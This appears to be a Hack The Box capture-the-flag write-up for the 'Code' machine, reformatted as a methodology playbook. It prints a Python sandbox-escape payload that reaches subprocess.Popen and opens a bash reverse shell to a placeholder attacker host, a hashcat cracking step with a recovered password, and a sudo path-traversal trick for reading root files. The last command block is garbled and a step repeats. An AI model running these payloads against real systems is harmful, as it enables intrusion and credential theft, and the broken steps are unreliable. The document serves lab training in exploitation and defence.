# Code

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0920CBFAB25B1D1B`
> Repository: momenbasel/htb-writeups
> Original path: machines/easy/Code/README.md
> Source: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/easy/Code/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Hack The Box
**Difficulty:** easy

## Description

Code is a Python in-browser code editor. Dangerous keywords (e.g. import, os, subprocess, exec, eval, open, ) are blocklisted - but only string-based, so the execution environment still holds dangerous objects in memory. By walking the object graph via ().class.base.subclasses() and selecting subprocess.Popen by numeric index (commonly 317), the filter is bypassed and arbitrary commands run. Post-shell, web-app SQLite holds bcrypt creds; root falls to a sudo rule for /usr/bin/backy.sh that allows path-traversal in the JSON config to read /root/root.txt.

## Concept

Code is a Python in-browser code editor. Dangerous keywords (e.g. import, os, subprocess, exec, eval, open, ) are blocklisted - but only string-based, so the execution environment still holds dangerous objects in memory. By walking the object graph via ().class.base.subclasses() and selecting subprocess.Popen by numeric index (commonly 317), the filter is bypassed and arbitrary commands run. Post-shell, web-app SQLite holds bcrypt creds; root falls to a sudo rule for /usr/bin/backy.sh that allows path-traversal in the JSON config to read /root/root.txt.

## Objective

Reproduce the documented solution for Code and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 5/5 snippets parsed; none executed.

## Indicators

- Python sandbox escape via subclass enumeration
- String-based keyword blocklists are insufficient (objects remain reachable)
- ().class.base.subclasses() -> subprocess.Popen
- Avoiding banned identifiers using index access and chained attribute lookups
- bcrypt hash cracking with hashcat -m 3200
- backy (Python backup tool) JSON config directories_to_archive path traversal under sudo

## Tools

nmap, python, strings, hashcat

## Phases

### recon: 1. Recon

Perform the documented 1. Recon step.

```bash
nmap -p- --min-rate=10000 -sV -sC code.htb
# 22  ssh
# 5000  http -> Flask: Python Playground
```

### analysis: 2. Sandbox Escape

The editor filters tokens like import, os, exec, eval, class, subprocess, but the runtime still has every loaded class. Use list-indexing to never name a banned token: <REDACTED_SECRET> variant uses chained attribute strings via getattr/type to dodge the filter when it is regex-based. Shell as app-production.

```python
# Find subprocess.Popen index (varies; iterate or precompute)
for i, c in enumerate(().__class__.__mro__[-1].__subclasses__()):
    if c.__name__ == 'Popen': print(i)
# e.g. 317

# Bypass: avoid "__" by hex-rope construction, or wrap in getattr()
P = ().__class__.__mro__[-1].__subclasses__()[317]
P(['bash','-c','bash -i >& /dev/tcp/ATTACKER/4444 0>&1'])
```

### lateral_movement: 3. User Pivot

Site SQLite (/var/www/app/instance/database.db) holds bcrypt hashes for martin and others. Crack: su martin (or SSH as martin).

```bash
hashcat -m 3200 hashes.txt /usr/share/wordlists/rockyou.txt
# martin:nafeelswordsmaster
```

### privilege_escalation: 4. Root via Sudo Backy

backy.sh reads the JSON config and tar-archives directories_to_archive. The path validation in task.py strips /root but not ..:

```bash
sudo -l
# (root) NOPASSWD: /usr/bin/backy.sh /root/backy.conf
```

### privilege_escalation: 4. Root via Sudo Backy (command 2)

backy.sh reads the JSON config and tar-archives directories_to_archive. The path validation in task.py strips /root but not ..:

```bash
mkdir /tmp/exf && cd /tmp/exf
cat > cfg.json  root.txt, /root/.ssh/id_rsa
```

## Lessons Learned

- Blocklist filters are bypassable; allowlists or proper sandboxes (e.g. RestrictedPython, gVisor, eBPF policies) are necessary.
- Once the runtime has dangerous classes, every identifier access is an attack surface - indexing, getattr, dict lookups all work.
- sudo to a script that consumes a JSON/YAML config is equivalent to sudo to whatever the script lets the config control.
- .. is still the most reliable path-traversal token in 2026.

## Source

- Repository: `momenbasel/htb-writeups`
- Path: `machines/easy/Code/README.md`
- Commit: `a3a1efa73e3a935bc423941ac622fde48475b6c6`
- URL: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/easy/Code/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
